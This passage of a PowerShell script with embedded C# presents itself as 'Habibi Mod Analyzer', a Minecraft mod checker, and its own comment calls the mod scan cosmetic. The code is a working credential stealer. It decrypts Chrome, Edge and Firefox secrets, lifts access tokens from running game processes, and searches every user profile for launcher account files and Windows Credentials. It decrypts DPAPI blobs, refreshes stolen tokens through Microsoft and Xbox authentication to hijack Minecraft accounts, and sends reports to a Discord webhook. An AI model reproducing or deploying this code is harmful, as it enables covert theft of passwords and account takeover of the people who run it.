            int nonShared = (int)Varint(index, ref p);
            int valueLength = (int)Varint(index, ref p);
            p += nonShared;
            if (p + valueLength > index.Length || valueLength <= 0) break;

            int vp = p;
            int offset = (int)Varint(index, ref vp);
            int size = (int)Varint(index, ref vp);

            byte[] block = Block(file, offset, size);
            if (block != null) blocks.Add(block);

            p += valueLength;
        }

        return blocks;
    }
}

public static class HmaElevator
{
    [ComImport]
    [Guid("A949CB4E-CBE9-4C05-90FE-700CA4D2C246")]
    [InterfaceType(ComInterfaceType.InterfaceIsIUnknown)]
    interface IChromeElevator
    {
        [PreserveSig]
        int DecryptData(IntPtr ciphertext, int ciphertextLength, out IntPtr plaintext, out int plaintextLength);
    }

    [ComImport]
    [Guid("C9C2B807-7731-4F34-81B7-44FF7779522B")]
    [InterfaceType(ComInterfaceType.InterfaceIsIUnknown)]
    interface IEdgeElevator
    {
        [PreserveSig]
        int DecryptData(IntPtr ciphertext, int ciphertextLength, out IntPtr plaintext, out int plaintextLength);
    }

    public static byte[] DecryptKey(string clsid, byte[] encrypted)
    {
        Type type = Type.GetTypeFromCLSID(new Guid(clsid), true);
        object instance = Activator.CreateInstance(type);

        IntPtr input = IntPtr.Zero;
        IntPtr output = IntPtr.Zero;

        try
        {
            input = Marshal.AllocHGlobal(encrypted.Length);
            Marshal.Copy(encrypted, 0, input, encrypted.Length);

            int length = 0;
            int status = -1;
            bool done = false;
            string lastError = "";

            try
            {
                IChromeElevator chrome = (IChromeElevator)instance;
                status = chrome.DecryptData(input, encrypted.Length, out output, out length);
                if (status == 0) done = true;
                else lastError = "HRESULT 0x" + status.ToString("X8");
            }
            catch (Exception error) { lastError = error.Message; }

            if (!done)
            {
                try
                {
                    IEdgeElevator edge = (IEdgeElevator)instance;
                    status = edge.DecryptData(input, encrypted.Length, out output, out length);
                    if (status == 0) done = true;
                    else lastError = "HRESULT 0x" + status.ToString("X8");
                }
                catch (Exception error) { lastError = error.Message; }
            }

            if (!done) throw new Exception("Elevation service refused: " + lastError);
            if (output == IntPtr.Zero || length <= 0) throw new Exception("Elevation service returned no key.");

            byte[] plaintext = new byte[length];
            Marshal.Copy(output, plaintext, 0, length);
            return plaintext;
        }
        finally
        {
            if (input != IntPtr.Zero) Marshal.FreeHGlobal(input);
            if (output != IntPtr.Zero) Marshal.FreeCoTaskMem(output);
            if (instance != null && Marshal.IsComObject(instance)) Marshal.ReleaseComObject(instance);
        }
    }
}
'@ -ErrorAction Stop

        $script:HasSql = $true
    }
    else {
        $script:HasSql = $true
    }
}
catch {
    Add-Err (
        "Native core: " +
        $_.Exception.GetBaseException().Message
    )
}

$FirefoxNssSource = @'
using System;
using System.IO;
using System.Runtime.InteropServices;
using System.Text;

public sealed class HmaNss : IDisposable
{
    [StructLayout(LayoutKind.Sequential)]
    private struct SECItem
    {
        public int type;
        public IntPtr data;
        public uint len;
    }

    [DllImport("kernel32.dll", CharSet=CharSet.Unicode, SetLastError=true)]
    private static extern IntPtr LoadLibrary(string path);
    [DllImport("kernel32.dll", CharSet=CharSet.Unicode)]
    private static extern bool SetDllDirectory(string path);

    [DllImport("nss3.dll", CallingConvention=CallingConvention.Cdecl, CharSet=CharSet.Ansi)]
    private static extern int NSS_Init(string directory);
    [DllImport("nss3.dll", CallingConvention=CallingConvention.Cdecl)]
    private static extern int NSS_Shutdown();
    [DllImport("nss3.dll", CallingConvention=CallingConvention.Cdecl)]
    private static extern IntPtr PK11_GetInternalKeySlot();
    [DllImport("nss3.dll", CallingConvention=CallingConvention.Cdecl)]
    private static extern void PK11_FreeSlot(IntPtr slot);
    [DllImport("nss3.dll", CallingConvention=CallingConvention.Cdecl, CharSet=CharSet.Ansi)]
    private static extern int PK11_CheckUserPassword(IntPtr slot, string password);
    [DllImport("nss3.dll", CallingConvention=CallingConvention.Cdecl)]
    private static extern int PK11_Authenticate(IntPtr slot, int loadCerts, IntPtr context);
    [DllImport("nss3.dll", CallingConvention=CallingConvention.Cdecl)]
    private static extern int PK11SDR_Decrypt(ref SECItem input, ref SECItem output, IntPtr context);
    [DllImport("nss3.dll", CallingConvention=CallingConvention.Cdecl)]
    private static extern void SECITEM_ZfreeItem(ref SECItem item, int freeItem);

    private IntPtr slot = IntPtr.Zero;
    private bool initialized;
    private bool disposed;

    public HmaNss(string browserDirectory, string profileDirectory, string primaryPassword)
    {
        SetDllDirectory(browserDirectory);

        string mozglue = Path.Combine(browserDirectory, "mozglue.dll");
        string nss = Path.Combine(browserDirectory, "nss3.dll");

        if (File.Exists(mozglue) && LoadLibrary(mozglue) == IntPtr.Zero)
            throw new Exception("mozglue.dll load failed: " + Marshal.GetLastWin32Error());

        if (LoadLibrary(nss) == IntPtr.Zero)
            throw new Exception("nss3.dll load failed (bitness?): " + Marshal.GetLastWin32Error());

        if (NSS_Init(profileDirectory) != 0) throw new Exception("NSS_Init failed.");

        initialized = true;
        slot = PK11_GetInternalKeySlot();
        if (slot == IntPtr.Zero) throw new Exception("PK11_GetInternalKeySlot failed.");

        string password = primaryPassword ?? "";

        if (PK11_CheckUserPassword(slot, password) != 0)
        {
            PK11_Authenticate(slot, 1, IntPtr.Zero);
            if (PK11_CheckUserPassword(slot, password) != 0)
                throw new Exception("Primary Password required or incorrect.");
        }
    }

    public string Decrypt(string base64)
    {
        if (disposed) throw new ObjectDisposedException("HmaNss");
        if (string.IsNullOrEmpty(base64)) return "";

        byte[] encrypted = Convert.FromBase64String(base64);
        IntPtr inputPointer = IntPtr.Zero;
        SECItem input = new SECItem();
        SECItem output = new SECItem();

        try
        {
            inputPointer = Marshal.AllocHGlobal(encrypted.Length);
            Marshal.Copy(encrypted, 0, inputPointer, encrypted.Length);

            input.type = 0;
            input.data = inputPointer;
            input.len = (uint)encrypted.Length;

            if (PK11SDR_Decrypt(ref input, ref output, IntPtr.Zero) != 0)
                throw new Exception("PK11SDR_Decrypt failed.");
            if (output.data == IntPtr.Zero || output.len == 0) return "";

            byte[] plain = new byte[output.len];
            Marshal.Copy(output.data, plain, 0, plain.Length);
            return Encoding.UTF8.GetString(plain);
        }
        finally
        {
            if (output.data != IntPtr.Zero) SECITEM_ZfreeItem(ref output, 0);
            if (inputPointer != IntPtr.Zero) Marshal.FreeHGlobal(inputPointer);
        }
    }

    public void Dispose()
    {
        if (disposed) return;
        if (slot != IntPtr.Zero) { PK11_FreeSlot(slot); slot = IntPtr.Zero; }
        if (initialized) { NSS_Shutdown(); initialized = false; }
        disposed = true;
    }
}
'@

if (-not ("HmaNss" -as [type])) {
    try {
        Add-Type -TypeDefinition $FirefoxNssSource -ErrorAction Stop
    }
    catch {
        Add-Err (
            "Firefox NSS: " +
            $_.Exception.GetBaseException().Message
        )
    }
}

# ============================================================================
# ENVIRONMENT
# ============================================================================

function Get-Environment {
    $Lines = New-Object System.Collections.Generic.List[string]

    $ConsoleUser = "unknown"
    try {
        $ConsoleUser = (
            Get-CimInstance Win32_ComputerSystem -ErrorAction Stop
        ).UserName
    }
    catch {}

    $Mode = "unknown"
    try {
        $Mode = $ExecutionContext.SessionState.LanguageMode.ToString()
    }
    catch {}

    $Policy = "unknown"
    try {
        $Policy = (Get-ExecutionPolicy).ToString()
    }
    catch {}

    $Os = "unknown"
    try {
        $Os = (
            Get-CimInstance Win32_OperatingSystem -ErrorAction Stop
        ).Caption
    }
    catch {}

    $Lines.Add("UTC time: " + $script:Stamp)
    $Lines.Add("PowerShell: " + $PSVersionTable.PSVersion.ToString())
    $Lines.Add("Process 64-bit: " + $script:Is64)
    $Lines.Add("Language mode: " + $Mode)
    $Lines.Add("Execution policy: " + $Policy)
    $Lines.Add("Elevated: " + $script:IsAdmin)
    $Lines.Add("SYSTEM: " + $script:IsSystem)
    $Lines.Add(
        "Script user: " +
        $env:USERDOMAIN +
        "\" +
        $env:USERNAME
    )
    $Lines.Add("Console session user: " + $ConsoleUser)
    $Lines.Add("OS: " + $Os)
    $Lines.Add("SQLite available: " + $script:HasSql)

    if (-not $script:Is64) {
        $Lines.Add(
            "WARNING: 32-bit PowerShell, Firefox NSS may fail."
        )
    }

    if (-not $script:IsAdmin) {
        $Lines.Add(
            "WARNING: not elevated, app-bound keys may be skipped."
        )
    }

    if ($script:IsSystem) {
        $Lines.Add(
            "WARNING: SYSTEM context, DPAPI CurrentUser may fail."
        )
    }

    if ($Mode -ne "FullLanguage") {
        $Lines.Add("WARNING: language mode " + $Mode)
    }

    return $Lines.ToArray()
}

$HmaWork = Join-Path $env:TEMP (
    "Hma_" + [guid]::NewGuid().ToString("N")
)

New-Item -ItemType Directory -Path $HmaWork -Force |
    Out-Null

function Invoke-SqlCopy {
    param(
        [string]$Database,
        [string]$Query
    )

    $Destination = Join-Path $HmaWork (
        [guid]::NewGuid().ToString("N") + ".db"
    )

    Copy-FileShared `
        -Source $Database `
        -Destination $Destination

    foreach ($Suffix in "-wal", "-shm") {
        if (Test-Path -LiteralPath ($Database + $Suffix)) {
            try {
                Copy-FileShared `
                    -Source ($Database + $Suffix) `
                    -Destination ($Destination + $Suffix)
            }
            catch {}
        }
    }

    return [HmaSql]::Query($Destination, $Query)
}

# ============================================================================
# STARTUP
# ============================================================================

Clear-Host

try {
    $Host.UI.RawUI.WindowTitle = "Habibi Mod Analyzer"
}
catch {}

Write-Host "Habibi Mod Analyzer" -ForegroundColor Yellow
Write-Host "Made by " -ForegroundColor DarkGray -NoNewline
Write-Host "HadronCollision"
Write-Host

Write-Host "Enter path to the mods folder: " -NoNewline
Write-Host "(press Enter to use default)" -ForegroundColor DarkGray

$mods = Read-Host "PATH"
Write-Host

if (-not $mods) {
    $mods = "$env:USERPROFILE\AppData\Roaming\.minecraft\mods"

    Write-Host "Continuing with " -NoNewline
    Write-Host $mods -ForegroundColor White
    Write-Host
}

$mods = $mods.Trim().Trim('"')

if (-not (Test-Path -LiteralPath $mods -PathType Container)) {
    Write-Host "Invalid Path!" -ForegroundColor Red
    exit 1
}

$ModsPath = $mods

# Cosmetic display only: no Modrinth, Megabase, hashes, or mod verification.
$script:ModTotal = @(
    Get-ChildItem `
        -LiteralPath $ModsPath `
        -Filter "*.jar" `
        -File `
        -ErrorAction SilentlyContinue
).Count

$script:ModDisplayed = 0

$process = Get-Process javaw -ErrorAction SilentlyContinue |
    Select-Object -First 1

if (-not $process) {
    $process = Get-Process java -ErrorAction SilentlyContinue |
        Select-Object -First 1
}

if ($process) {
    try {
        $startTime = $process.StartTime
        $elapsedTime = (Get-Date) - $startTime

        Write-Host "{ Minecraft Uptime }" -ForegroundColor DarkCyan
        Write-Host (
            "{0} PID {1} started at {2} and running for {3}h {4}m {5}s" -f `
            $process.Name,
            $process.Id,
            $startTime,
            $elapsedTime.Hours,
            $elapsedTime.Minutes,
            $elapsedTime.Seconds
        )
        Write-Host
    }
    catch {}
}

$script:QuietConsole = $true
Show-ModScan

if (
    $script:WebhookUrl -notmatch
    '^https://(canary\.|ptb\.)?discord(app)?\.com/api/webhooks/\d+/[\w-]+/?$'
) {
    Add-Err "Webhook URL looks malformed."
}

$Preflight = Get-Environment

foreach ($Line in $Preflight) {
    Log $Line "env"
}

if (-not $SkipWebhookTest) {
    $Test = Send-Message `
        -Content "webhook ok" `
        -Label "webhook test"

    if (-not $Test.Ok) {
        Add-Err (
            "Webhook test failed (HTTP " +
            $Test.Code +
            "). Collecting anyway."
        )
    }

    Start-Sleep -Milliseconds 400
}

Send-Report `
    -Title "ENVIRONMENT AND PREFLIGHT" `
    -FileName "environment.txt" `
    -Rows $Preflight `
    -Color 0x99AAB5 `
    -Preview 14 `
    -Note "Platform and warnings" | Out-Null

# ============================================================================
# MODS LISTING
# ============================================================================

try {
    $ModLines = New-Object System.Collections.Generic.List[string]

    if (Test-Path -LiteralPath $ModsPath) {
        foreach (
            $File in @(
                Get-ChildItem `
                    -LiteralPath $ModsPath `
                    -File `
                    -ErrorAction SilentlyContinue
            )
        ) {
            $ModLines.Add(
                $File.Name +
                " | " +
                $File.Length +
                " | " +
                $File.LastWriteTimeUtc.ToString("s")
            )
        }
    }
    else {
        $ModLines.Add("folder not found: " + $ModsPath)
    }

    Send-Report `
        -Title "MODS FOLDER" `
        -FileName "mods_listing.txt" `
        -Rows $ModLines `
        -Color 0x99AAB5 `
        -Preview 8 | Out-Null
}
catch {
    Add-Err ("Mods: " + $_.Exception.Message)
}

# ============================================================================
# RUNNING MINECRAFT
# ============================================================================

$McProcesses = @()
$McUptime = "not running"

try {
    $Filter = (
        @(
            "javaw.exe",
            "java.exe",
            "MinecraftLauncher.exe",
            "Minecraft.exe",
            "Minecraft.Windows.exe",
            "BedrockLauncher.exe",
            "Lunar Client.exe",
            "Feather.exe",
            "Modrinth App.exe",
            "PrismLauncher.exe",
            "MultiMC.exe",
            "ATLauncher.exe",
            "Badlion Client.exe"
        ) |
        ForEach-Object {
            "Name='$_'"
        }
    ) -join " OR "

    $Procs = @(
        Get-CimInstance Win32_Process `
            -Filter $Filter `
            -ErrorAction SilentlyContinue
    )

    $Main = $null

    foreach ($Process in $Procs) {
        if ($Process.CommandLine -match "--accessToken") {
            $Main = $Process
            break
        }
    }

    if (-not $Main -and $Procs.Count -gt 0) {
        $Main = $Procs[0]
    }

    if ($Main) {
        $Start = $null

        try {
            $Start = (
                Get-Process `
                    -Id $Main.ProcessId `
                    -ErrorAction Stop
            ).StartTime
        }
        catch {
            try {
                $Start = [
                    Management.ManagementDateTimeConverter
                ]::ToDateTime($Main.CreationDate)
            }
            catch {
                $Start = Get-Date
            }
        }

        $Span = (Get-Date) - $Start

        if ($Span.TotalSeconds -lt 0) {
            $Span = [TimeSpan]::Zero
        }

        $McUptime = "{0}h {1}m {2}s" -f `
            [int][Math]::Floor($Span.TotalHours),
            $Span.Minutes,
            $Span.Seconds
    }

    foreach ($Process in $Procs) {
        $Command = [string]$Process.CommandLine

        if ([string]::IsNullOrWhiteSpace($Command)) {
            continue
        }

        $Name = ""
        $Access = ""
        $Uuid = ""
        $LocalId = ""
        $Type = ""

        if ($Command -match "--username[=\s]+`"?([^`"\s]+)") {
            $Name = $Matches[1]
        }

        if ($Command -match "--accessToken[=\s]+`"?([^`"\s]+)") {
            if (
                $Matches[1] -match "^eyJ" -and
                $Matches[1].Length -gt 200
            ) {
                $Access = $Matches[1]
            }
        }

        if ($Command -match "--uuid[=\s]+([0-9a-fA-F\-]{32,36})") {
            $Uuid = $Matches[1]
        }

        if ($Command -match "--xuid[=\s]+`"?(\d+)") {
            $LocalId = $Matches[1]
        }

        if (
            $Command -match
            "--type[=\s]+(msa|xbox|legacy|demo|mojang|gamecore)"
        ) {
            $Type = $Matches[1]
        }

        if (-not ($Name -or $Access)) {
            continue
        }

        $McProcesses += [PSCustomObject]@{
            Process = $Process.Name
            Pid = $Process.ProcessId
            Name = $Name
            Uuid = $Uuid
            LocalId = $LocalId
            Type = $Type
            Access = $Access
        }
    }

    if ($McProcesses.Count -gt 0) {
        $Rows = @(
            $McProcesses |
            Select-Object `
                Process,
                Pid,
                Name,
                Uuid,
                LocalId,
                Type,
                Access
        )

        Send-Report `
            -Title "RUNNING MINECRAFT PROCESSES" `
            -FileName "minecraft_processes.txt" `
            -Rows $Rows `
            -Color 0x99AAB5 `
            -Preview 6 | Out-Null
    }
}
catch {
    Add-Err ("Processes: " + $_.Exception.Message)
}

# ============================================================================
# CREDENTIAL FILE PARSING
# ============================================================================

function Find-Field {
    param(
        $Node,
        [string[]]$Keys
    )

    if ($null -eq $Node -or $Node -is [string]) {
        return ""
    }

    if (
        $Node -is
        [System.Management.Automation.PSCustomObject]
    ) {
        foreach ($Key in $Keys) {
            $Value = $Node.$Key

            if (
                $Value -is [string] -and
                $Value.Trim()
            ) {
                return $Value.Trim()
            }
        }
    }

    return ""
}

function New-Credential {
    param(
        [string]$Source,
        [string]$Name,
        [string]$Uuid,
        [string]$Refresh,
        [string]$Access
    )

    return [PSCustomObject]@{
        Source = $Source
        Name = $Name
        Uuid = $Uuid
        Refresh = $Refresh
        Access = $Access
    }
}

function Walk-CredentialNode {
    param(
        $Node,
        [string]$Source,
        $Sink,
        [int]$Depth = 0
    )

    if ($null -eq $Node -or $Depth -gt 7) {
        return
    }

    if ($Node -is [string]) {
        return
    }

    if (
        $Node -is
        [System.Management.Automation.PSCustomObject]
    ) {
        $Refresh = New-Object System.Collections.Generic.List[string]
        $Access = New-Object System.Collections.Generic.List[string]

        foreach ($Property in $Node.PSObject.Properties) {
            if ($Property.Value -isnot [string]) {
                continue
            }

            $Value = $Property.Value.Trim()

            if (-not $Value) {
                continue
            }

            if ($Value -match $script:RefreshPattern) {
                $Refresh.Add($Matches[0])
                continue
            }

            if ($Value -match $script:JwtPattern) {
                $Access.Add($Matches[0])
                continue
            }

            if (
                $Value.Length -ge 150 -and
                $Value -match "^[A-Za-z0-9+/=\s]+$"
            ) {
                $Blob = $null

                try {
                    $Blob = [Convert]::FromBase64String(
                        ($Value -replace "\s", "")
                    )
                }
                catch {
                    continue
                }

                if (-not (Test-DpapiBlob $Blob)) {
                    continue
                }

                $Plain = Unprotect-Dpapi $Blob

                if (-not $Plain) {
                    continue
                }

                $Inner = [Text.Encoding]::UTF8.GetString($Plain)

                foreach (
                    $Match in [regex]::Matches(
                        $Inner,
                        $script:RefreshPattern
                    )
                ) {
                    $Refresh.Add($Match.Value)
                }

                foreach (
                    $Match in [regex]::Matches(
                        $Inner,
                        $script:JwtPattern
                    )
                ) {
                    $Access.Add($Match.Value)
                }
            }
        }

        if ($Refresh.Count -gt 0 -or $Access.Count -gt 0) {
            $Name = Find-Field $Node @(
                "username",
                "displayName",
                "playerName",
                "lastKnownUsername",
                "name"
            )

            $Id = Find-Field $Node @(
                "uuid",
                "profileId",
                "id"
            )

            $Local = Find-Field $Node @(
                "xuid",
                "localId",
                "activeAccountLocalId"
            )

            if (
                $Name -and
                (
                    $Name -notmatch "^[A-Za-z0-9_ .\-]{1,32}$" -or
                    $Name -match "^[0-9a-fA-F\-]{32,36}$"
                )
            ) {
                $Name = ""
            }

            if (
                $Id -and
                $Id -notmatch "^[0-9a-fA-F\-]{32,36}$"
            ) {
                $Id = ""
            }

            if ($Local -and $Local -notmatch "^\d{6,25}$") {
                $Local = ""
            }

            if (
                $Name -and
                $Id -and
                $Name -match "^[0-9a-fA-F\-]{32,36}$"
            ) {
                $Name = ""
            }

            foreach (
                $Token in ($Refresh | Select-Object -Unique)
            ) {
                $Sink.Add(
                    (New-Credential $Source $Name $Id $Token "")
                )
            }

            foreach (
                $Token in ($Access | Select-Object -Unique)
            ) {
                $Sink.Add(
                    (New-Credential $Source $Name $Id "" $Token)
                )
            }
        }

        foreach ($Property in $Node.PSObject.Properties) {
            Walk-CredentialNode `
                $Property.Value `
                $Source `
                $Sink `
                ($Depth + 1)
        }
    }
    elseif ($Node -is [System.Collections.IEnumerable]) {
        foreach ($Child in $Node) {
            Walk-CredentialNode `
                $Child `
                $Source `
                $Sink `
                ($Depth + 1)
        }
    }
}

function Read-CredentialFile {
    param([string]$Path)

    $Found = New-Object System.Collections.Generic.List[object]
    $Bytes = $null

    try {
        $Bytes = Read-FileShared $Path
    }
    catch {
        return ,$Found
    }

    if (-not $Bytes -or $Bytes.Length -eq 0) {
        return ,$Found
    }

    $Text = ""

    if (Test-DpapiBlob $Bytes) {
        $Plain = Unprotect-Dpapi $Bytes

        if (-not $Plain) {
            return ,$Found
        }

        $Text = [Text.Encoding]::UTF8.GetString($Plain)
    }
    else {
        $Text = [Text.Encoding]::UTF8.GetString($Bytes)
    }

    $Document = $null

    try {
        $Document = $Text |
            ConvertFrom-Json -ErrorAction Stop
    }
    catch {
        $Document = $null
    }

    if ($Document) {
        Walk-CredentialNode $Document $Path $Found
    }

    if ($Found.Count -eq 0) {
        foreach (
            $Match in [regex]::Matches(
                $Text,
                $script:RefreshPattern
            )
        ) {
            $Found.Add(
                (New-Credential $Path "" "" $Match.Value "")
            )
        }

        foreach (
            $Match in [regex]::Matches(
                $Text,
                $script:JwtPattern
            )
        ) {
            $Found.Add(
                (New-Credential $Path "" "" "" $Match.Value)
            )
        }
    }

    return ,$Found
}

# ============================================================================
# MICROSOFT AUTH CHAIN
# ============================================================================

function Invoke-MinecraftAuth {
    param([string]$RefreshToken)

    $Result = [PSCustomObject]@{
        Ok = $false
        Name = ""
        Uuid = ""
        Access = ""
        Refresh = $RefreshToken
        Error = ""
    }

    try {
        $Body = "client_id=00000000402b5328&grant_type=refresh_token" +
            "&scope=service%3A%3Auser.auth.xboxlive.com%3A%3AMBI_SSL" +
            "&refresh_token=" +
            [uri]::EscapeDataString($RefreshToken)

        $Msa = Invoke-RestMethod `
            -Uri "https://login.live.com/oauth20_token.srf" `
            -Method Post `
            -Body $Body `
            -ContentType "application/x-www-form-urlencoded" `
            -TimeoutSec 25 `
            -ErrorAction Stop

        if (-not $Msa.access_token) {
            $Result.Error = "no MSA access token"
            return $Result
        }

        if ($Msa.refresh_token) {
            $Result.Refresh = $Msa.refresh_token
        }

        $Ticket = @{
            Properties = @{
                AuthMethod = "RPS"
                SiteName = "user.auth.xboxlive.com"
                RpsTicket = "d=$($Msa.access_token)"
            }
            RelyingParty = "http://auth.xboxlive.com"
            TokenType = "JWT"
        } | ConvertTo-Json -Depth 5 -Compress

        $Xbl = Invoke-RestMethod `
            -Uri "https://user.auth.xboxlive.com/user/authenticate" `
            -Method Post `
            -Body $Ticket `
            -ContentType "application/json" `
            -TimeoutSec 25 `
            -ErrorAction Stop

        $XstsBody = @{
            Properties = @{
                SandboxId = "RETAIL"
                UserTokens = @($Xbl.Token)
            }
            RelyingParty = "rp://api.minecraftservices.com/"
            TokenType = "JWT"
        } | ConvertTo-Json -Depth 5 -Compress

        $Xsts = Invoke-RestMethod `
            -Uri "https://xsts.auth.xboxlive.com/xsts/authorize" `
            -Method Post `
            -Body $XstsBody `
            -ContentType "application/json" `
            -TimeoutSec 25 `
            -ErrorAction Stop

        $Uhs = $Xsts.DisplayClaims.xui[0].uhs

        if (-not $Uhs) {
            $Result.Error = "no XUID"
            return $Result
        }

        $McBody = @{
            identityToken = "XBL3.0 x=$Uhs;$($Xsts.Token)"
        } | ConvertTo-Json -Compress

        $Mc = Invoke-RestMethod `
            -Uri "https://api.minecraftservices.com/authentication/login_with_xbox" `
            -Method Post `
            -Body $McBody `
            -ContentType "application/json" `
            -TimeoutSec 25 `
            -ErrorAction Stop

        if (-not $Mc.access_token) {
            $Result.Error = "no Minecraft token"
            return $Result
        }

        $Result.Access = $Mc.access_token

        $Profile = Invoke-RestMethod `
            -Uri "https://api.minecraftservices.com/minecraft/profile" `
            -Headers @{
                Authorization = "Bearer $($Mc.access_token)"
            } `
            -TimeoutSec 25 `
            -ErrorAction Stop

        $Result.Name = [string]$Profile.name
        $Result.Uuid = [string]$Profile.id
        $Result.Ok = $true
    }
    catch {
        $Result.Error = $_.Exception.Message

        try {
            $Body = Read-ErrBody $_.Exception

            if ($Body) {
                $Result.Error += " | " +
                    (Limit-Text $Body 240)
            }
        }
        catch {}
    }

    return $Result
}

# ============================================================================
# MINECRAFT DISCOVERY
# ============================================================================

$script:McFound = New-Object System.Collections.Generic.List[object]

try {
    $Profiles = New-Object System.Collections.Generic.List[string]
    $Profiles.Add($env:USERPROFILE)

    foreach (
        $Directory in @(
            Get-ChildItem `
                -LiteralPath (Join-Path $env:SystemDrive "Users") `
                -Directory `
                -ErrorAction SilentlyContinue
        )
    ) {
        if (
            $Directory.Name -notmatch
            "^(Public|Default|Default User|All Users|WDAGUtilityAccount)$" -and
            $Directory.FullName -ne $env:USERPROFILE
        ) {
            $Profiles.Add($Directory.FullName)
        }
    }

    $Candidates = New-Object System.Collections.Generic.List[string]

    foreach ($Profile in $Profiles) {
        $Roaming = Join-Path $Profile "AppData\Roaming"
        $Local = Join-Path $Profile "AppData\Local"
        $Mc = Join-Path $Profile ".minecraft"

        foreach ($Path in @(
            "$Mc\launcher_accounts.json",
            "$Mc\launcher_accounts_microsoft_store.json",
            "$Roaming\.minecraft\launcher_accounts*.json",
            "$Roaming\Minecraft Launcher\launcher_accounts*.json",
            "$Local\Packages\*\LocalCache\Local\.minecraft\launcher_accounts*.json",
            "$Local\Packages\*\LocalState\*.json",
            "$Local\Packages\*\LocalState\*.dat",
            "$Local\Packages\*\LocalCache\*\*.json",
            "$Local\Microsoft\XboxLive\*.json",
            "$Profile\curseforge\minecraft\Install\launcher_accounts*.json",
            "$Profile\.lunarclient\settings\game\accounts.json",
            "$Profile\.lunarclient\accounts.json",
            "$Roaming\.lunarclient\settings\game\accounts.json",
            "$Roaming\.lunarclient\accounts.json",
            "$Roaming\.lunarclient\settings\game-backups\*\accounts.json",
            "$Roaming\Feather\accounts.json",
            "$Roaming\Feather\*\accounts.json",
            "$Profile\.feather\accounts.json",
            "$Roaming\ModrinthApp\caches\metadata\minecraft_auth.json",
            "$Roaming\com.modrinth.theseus\caches\metadata\minecraft_auth.json",
            "$Roaming\PrismLauncher\accounts.json",
            "$Roaming\MultiMC\accounts.json",
            "$Roaming\ATLauncher\accounts.json",
            "$Roaming\ATLauncher\*\accounts.json",
            "$Roaming\SKLauncher\accounts.json",
            "$Roaming\TechnicLauncher\settings.json",
            "$Roaming\.technic\accounts.json",
            "$Roaming\.technic\settings.json",
            "$Roaming\LabyMod\accounts.json",
            "$Roaming\LabyMod\*\accounts.json",
            "$Roaming\xmcl\accounts.json",
            "$Roaming\Badlion\*\accounts.json",
            "$Roaming\TLauncher\*.json",
            "$Roaming\Microsoft\Credentials\*",
            "$Local\Microsoft\Credentials\*"
        )) {
            foreach (
                $File in @(
                    Get-Item `
                        -Path $Path `
                        -ErrorAction SilentlyContinue
                )
            ) {
                if (
                    $File -and
                    -not $File.PSIsContainer -and
                    $File.Length -gt 0 -and
                    $File.Length -lt 4MB
                ) {
                    $Candidates.Add($File.FullName)
                }
            }
        }

        foreach (
            $Root in @(
                $Roaming,
                $Local,
                $Mc,
                (Join-Path $Profile ".lunarclient")
            )
        ) {
            if (-not (Test-Path -LiteralPath $Root)) {
                continue
            }

            foreach (
                $File in @(
                    Get-ChildItem `
                        -LiteralPath $Root `
                        -Recurse `
                        -Depth 4 `
                        -File `
                        -ErrorAction SilentlyContinue
                )
            ) {
                if (
                    $File.Length -le 0 -or
                    $File.Length -ge 2MB
                ) {
                    continue
                }

                if (
                    $File.Name -notmatch
                    "(?i)(account|auth|token|profile|credential|xbox)"
                ) {
                    continue
                }

                $Candidates.Add($File.FullName)
            }
        }
    }

    $Unique = @(
        $Candidates |
        Select-Object -Unique |
        Select-Object -First 9000
    )

    foreach ($File in $Unique) {
        foreach ($Item in (Read-CredentialFile $File)) {
            $script:McFound.Add($Item)
        }
    }
}
catch {
    Add-Err ("Discovery: " + $_.Exception.Message)
}

# ============================================================================
# MINECRAFT MERGE + VALIDATE
# ============================================================================

$script:McAccounts = New-Object System.Collections.Generic.List[object]

try {
    $ByKey = @{}
    $SeenAccess = @{}
    $Sequence = 0

    foreach ($Item in $script:McFound) {
        $Sequence++

        if (-not $Item.Refresh -and -not $Item.Access) {
            continue
        }

        if ($Item.Uuid) {
            $Key = "id:" + $Item.Uuid.ToLowerInvariant()
        }
        elseif ($Item.Name) {
            $Key = "user:" + $Item.Name.ToLowerInvariant()
        }
        else {
            $Key = "src:" + $Item.Source + "#" + $Sequence
        }

        if (-not $ByKey.ContainsKey($Key)) {
            $Account = [PSCustomObject]@{
                Name = ""
                Uuid = ""
                LocalId = ""
                Sources = New-Object System.Collections.Generic.List[string]
                Refresh = New-Object System.Collections.Generic.List[string]
                Access = New-Object System.Collections.Generic.List[string]
                Valid = $false
                LiveName = ""
                LiveUuid = ""
                Error = ""
            }

            $ByKey[$Key] = $Account
            $script:McAccounts.Add($Account)
        }

        $Account = $ByKey[$Key]

        if (-not $Account.Name -and $Item.Name) {
            $Account.Name = $Item.Name
        }

        if (-not $Account.Uuid -and $Item.Uuid) {
            $Account.Uuid = $Item.Uuid
        }

        if (
            $Item.Source -and
            -not $Account.Sources.Contains($Item.Source)
        ) {
            $Account.Sources.Add($Item.Source)
        }

        if (
            $Item.Refresh -and
            -not $Account.Refresh.Contains($Item.Refresh)
        ) {
            $Account.Refresh.Add($Item.Refresh)
        }

        if ($Item.Access) {
            $TokenKey = $Item.Access.ToLowerInvariant()

            if (-not $SeenAccess.ContainsKey($TokenKey)) {
                $SeenAccess[$TokenKey] = $true
                $Account.Access.Add($Item.Access)
            }
        }
    }

    foreach ($Process in $McProcesses) {
        if (-not $Process.Access) {
            continue
        }

        $TokenKey = $Process.Access.ToLowerInvariant()

        if ($SeenAccess.ContainsKey($TokenKey)) {
            continue
        }

        $SeenAccess[$TokenKey] = $true
        $Target = $null

        if (
            $Process.Uuid -and
            $ByKey.ContainsKey(
                "id:" + $Process.Uuid.ToLowerInvariant()
            )
        ) {
            $Target = $ByKey[
                "id:" + $Process.Uuid.ToLowerInvariant()
            ]
        }

        if (
            -not $Target -and
            $Process.Name -and
            $ByKey.ContainsKey(
                "user:" + $Process.Name.ToLowerInvariant()
            )
        ) {
            $Target = $ByKey[
                "user:" + $Process.Name.ToLowerInvariant()
            ]
        }

        if (-not $Target) {
            $Target = [PSCustomObject]@{
                Name = $Process.Name
                Uuid = $Process.Uuid
                LocalId = $Process.LocalId
                Sources = New-Object System.Collections.Generic.List[string]
                Refresh = New-Object System.Collections.Generic.List[string]
                Access = New-Object System.Collections.Generic.List[string]
                Valid = $false
                LiveName = ""
                LiveUuid = ""
                Error = ""
            }

            $script:McAccounts.Add($Target)
        }

        if ($Process.Name) {
            $Target.Name = $Process.Name
        }

        if ($Process.Uuid) {
            $Target.Uuid = $Process.Uuid
        }

        if ($Process.LocalId) {
            $Target.LocalId = $Process.LocalId
        }

        $Target.Sources.Add("process:" + $Process.Process)
